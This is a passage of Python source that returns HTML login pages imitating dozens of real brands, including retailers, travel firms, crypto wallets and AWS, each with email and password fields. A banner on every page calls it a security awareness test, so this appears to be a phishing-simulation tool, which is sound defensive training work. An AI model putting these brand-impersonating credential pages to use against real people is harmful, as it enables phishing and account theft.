.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#0071ce;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0071ce;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Walmart</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _target_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Target</title>
<style>body{font-family:Arial;background:#cc0000;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#cc0000;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#cc0000;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">TARGET</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _best_buy_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Best Buy</title>
<style>body{font-family:Arial;background:#0046be;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#0046be;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0046be;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Best Buy</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _home_depot_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Home Depot</title>
<style>body{font-family:Arial;background:#f96302;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#f96302;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#f96302;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Home Depot</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _lowes_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Lowe's</title>
<style>body{font-family:Arial;background:#004990;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#004990;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#004990;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">LOWE'S</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _costco_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Costco</title>
<style>body{font-family:Arial;background:#e31837;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#e31837;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#e31837;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Costco</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _alibaba_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Alibaba</title>
<style>body{font-family:Arial;background:#ff6a00;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#ff6a00;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#ff6a00;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Alibaba</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _aliexpress_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>AliExpress</title>
<style>body{font-family:Arial;background:#e62e04;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#e62e04;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#e62e04;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">AliExpress</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _wish_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Wish</title>
<style>body{font-family:Arial;background:#2fb457;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#2fb457;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#2fb457;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Wish</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _etsy_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Etsy</title>
<style>body{font-family:Arial;background:#f45800;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#f45800;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#f45800;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Etsy</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _shopify_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Shopify</title>
<style>body{font-family:Arial;background:#96bf48;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#96bf48;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#96bf48;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Shopify</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    # Travel templates
    def _airbnb_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Airbnb</title>
<style>body{font-family:-apple-system,BlinkMacSystemFont;background:#ff5a5f;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#ff5a5f;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#ff5a5f;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">airbnb</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _booking_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Booking.com</title>
<style>body{font-family:Arial;background:#003580;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#003580;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#003580;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Booking.com</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _expedia_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Expedia</title>
<style>body{font-family:Arial;background:#ffcc00;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#00355f;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#00355f;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Expedia</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _tripadvisor_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Tripadvisor</title>
<style>body{font-family:Arial;background:#00aa6c;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#00aa6c;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#00aa6c;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Tripadvisor</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _uber_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Uber</title>
<style>body{font-family:Arial;background:#000;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#000;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#000;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Uber</div>
<form method="POST"><input type="text" name="email" placeholder="Email or phone" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Next</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _lyft_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Lyft</title>
<style>body{font-family:Arial;background:#ff00bf;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#ff00bf;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#ff00bf;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">lyft</div>
<form method="POST"><input type="text" name="email" placeholder="Email or phone" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _delta_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Delta Air Lines</title>
<style>body{font-family:Arial;background:#003366;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#003366;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#003366;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Delta</div>
<form method="POST"><input type="text" name="username" placeholder="SkyMiles number or username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _united_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>United Airlines</title>
<style>body{font-family:Arial;background:#0000cc;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#0000cc;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0000cc;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">United</div>
<form method="POST"><input type="text" name="username" placeholder="MileagePlus number" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _american_airlines_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>American Airlines</title>
<style>body{font-family:Arial;background:#0078d2;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#0078d2;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0078d2;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">American Airlines</div>
<form method="POST"><input type="text" name="username" placeholder="AAdvantage number" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _marriott_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Marriott</title>
<style>body{font-family:Arial;background:#9e1b32;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#9e1b32;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#9e1b32;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Marriott</div>
<form method="POST"><input type="text" name="username" placeholder="Email or Marriott Bonvoy number" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _hilton_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Hilton</title>
<style>body{font-family:Arial;background:#104c97;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#104c97;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#104c97;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Hilton</div>
<form method="POST"><input type="text" name="username" placeholder="Hilton Honors number or email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    # Cryptocurrency templates
    def _bitcoin_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Bitcoin Wallet</title>
<style>body{font-family:Arial;background:#f7931a;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#f7931a;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#f7931a;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">₿ Bitcoin</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _ethereum_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Ethereum Wallet</title>
<style>body{font-family:Arial;background:#627eea;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#627eea;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#627eea;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Ξ Ethereum</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _solana_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Solana Wallet</title>
<style>body{font-family:Arial;background:#9945ff;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#9945ff;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#9945ff;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">◎ Solana</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _cardano_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Cardano Wallet</title>
<style>body{font-family:Arial;background:#0033ad;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#0033ad;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0033ad;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">₳ Cardano</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _polkadot_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Polkadot Wallet</title>
<style>body{font-family:Arial;background:#e6007a;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#e6007a;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#e6007a;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">● Polkadot</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _chainlink_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Chainlink</title>
<style>body{font-family:Arial;background:#375bd2;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#375bd2;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#375bd2;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">⬡ Chainlink</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _uniswap_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Uniswap</title>
<style>body{font-family:Arial;background:#ff007a;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#ff007a;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#ff007a;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">🦄 Uniswap</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _opensea_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>OpenSea</title>
<style>body{font-family:Arial;background:#2081e2;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#2081e2;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#2081e2;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">OpenSea</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    # Cloud templates
    def _aws_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>AWS Console</title>
<style>body{font-family:'Amazon Ember',Arial;background:#232f3e;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#ff9900;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#ff9900;color:#111;border:none;border-radius:4px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">aws</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _azure_template(self) -> str:
        return """<!DOCTYPE html>
